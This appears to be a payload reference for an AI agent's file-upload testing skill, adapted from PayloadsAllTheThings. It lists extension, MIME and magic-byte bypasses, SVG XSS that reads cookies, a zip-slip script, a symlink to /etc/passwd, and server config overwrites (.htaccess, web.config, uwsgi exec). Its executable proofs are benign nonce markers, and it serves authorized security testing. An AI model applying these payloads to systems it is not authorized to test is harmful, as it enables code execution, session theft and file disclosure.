---
description: Extension bypass, Content-Type bypass, magic bytes, SVG XSS, zip slip
skill: file-upload-testing
source: PayloadsAllTheThings — Upload Insecure Files
source_revision: 3ac27901c711bdf3f5b65a7b1d1820a1f65bd09a
source_license: MIT; see THIRD_PARTY_NOTICES.md
---

# File Upload Bypass Payloads

> Notation: `PAYLOAD: php <code>` stands for `<code>` wrapped in a PHP open/close tag; expand it when building the request.
> The code is a benign nonce marker: execution is proven when the served file prints the nonce's
> hash. A persistent or interactive webshell is never the proof (`agent/skills/file-upload-testing/SKILL.md`).

> Source: PayloadsAllTheThings — Upload Insecure Files

## Extension Bypass

### PHP Alternatives

```
.php, .php3, .php4, .php5, .php7, .php8
.pht, .phps, .phar, .phpt, .pgif, .phtml, .phtm, .inc
```

### ASP/ASPX Alternatives

```
.asp, .aspx, .ashx, .asmx, .ascx, .config
.cer, .asa, .cdx
```

### JSP Alternatives

```
.jsp, .jspx, .jsw, .jsv, .jspf
```

### Bypass Techniques

```
# Double extension
shell.jpg.php
shell.png.php5

# Reverse double extension (Apache misconfiguration)
shell.php.jpg

# Case variation
shell.pHp
shell.PHP5
shell.PhAr

# Null byte (old systems)
shell.php%00.gif
shell.php\x00.png

# Trailing characters (Windows strips them)
shell.php......
shell.php%20
shell.php%0d%0a.jpg
shell.php/
shell.php.\

# Right-to-Left Override (RTLO)
shell.%E2%80%AEphp.jpg   -> displays as shell.gpj.php

# UTF-8 filename encoding
filename*=UTF8''shell%0a.txt
```

## Content-Type Bypass

Allowed MIME types to use:

```
image/gif
image/png
image/jpeg
image/svg+xml
```

## Magic Bytes

Prepend valid file signatures before malicious content:

```
GIF87a  or  GIF89a     -> GIF
\x89PNG\r\n\x1a\n      -> PNG
\xff\xd8\xff            -> JPEG
%PDF-1.5                -> PDF
PK\x03\x04              -> ZIP
```

### Example: GIF + PHP

```php
GIF89a
PAYLOAD: php echo md5('vigil-<nonce>');
```

## SVG XSS

```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"></svg>
```

```xml
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.cookie)</script>
</svg>
```

SVG can also trigger XXE and SSRF (see xxe-payloads.md).

## ZIP Path Traversal (Zip Slip)

Create a ZIP with traversal paths:

```python
import zipfile

with zipfile.ZipFile('evil.zip', 'w') as z:
    z.writestr('../../var/www/html/vigil-<nonce>.php', "PAYLOAD: php echo md5('vigil-<nonce>');")
```

```bash
# Using ln for symlink attacks
ln -s /etc/passwd symlink.txt
zip --symlinks evil.zip symlink.txt
```

## Polyglot Files

### JPEG + PHP

```bash
exiftool -Comment="PAYLOAD: php echo md5('vigil-<nonce>');" payload.jpg
# Rename to payload.php.jpg or use double extension bypass
```

## .user.ini (PHP)

Persistent target change: it alters how every PHP file in the directory runs, so it needs operator
approval first (`agent/shared-constraints.md` §1).

```ini
auto_prepend_file=shell.jpg
```

Upload as `.user.ini` — PHP will auto-include `shell.jpg` before every PHP file in the same directory.

## Windows NTFS Alternate Data Stream

```
shell.php::$DATA
```

Upload with `::$DATA` suffix — Windows strips the ADS notation, saving as `shell.php`.

## Configuration File Overwrite

Each overwrite below is a persistent target change that can break the application: operator
approval first (`agent/shared-constraints.md` §1), then a uniquely named upload directory where the
target allows it, and the original restored afterwards.

### .htaccess (Apache)

```apache
AddType application/x-httpd-php .rce
```

Upload as `.htaccess`, then upload `shell.rce`.

### web.config (IIS)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
  <system.webServer>
    <handlers accessPolicy="Read, Script, Write">
      <add name="web_config" path="*.config" verb="*"
           modules="IsapiModule"
           scriptProcessor="%windir%\system32\inetsrv\asp.dll"
           resourceType="Unspecified" requireAccess="Write" preCondition="bitness64" />
    </handlers>
    <security>
      <requestFiltering>
        <fileExtensions>
          <remove fileExtension=".config" />
        </fileExtensions>
      </requestFiltering>
    </security>
  </system.webServer>
</configuration>
```

### uwsgi.ini

```ini
[uwsgi]
; execute command on config load
exec = /bin/sh -c 'echo vigil-<nonce> > /tmp/vigil-<nonce>'
```
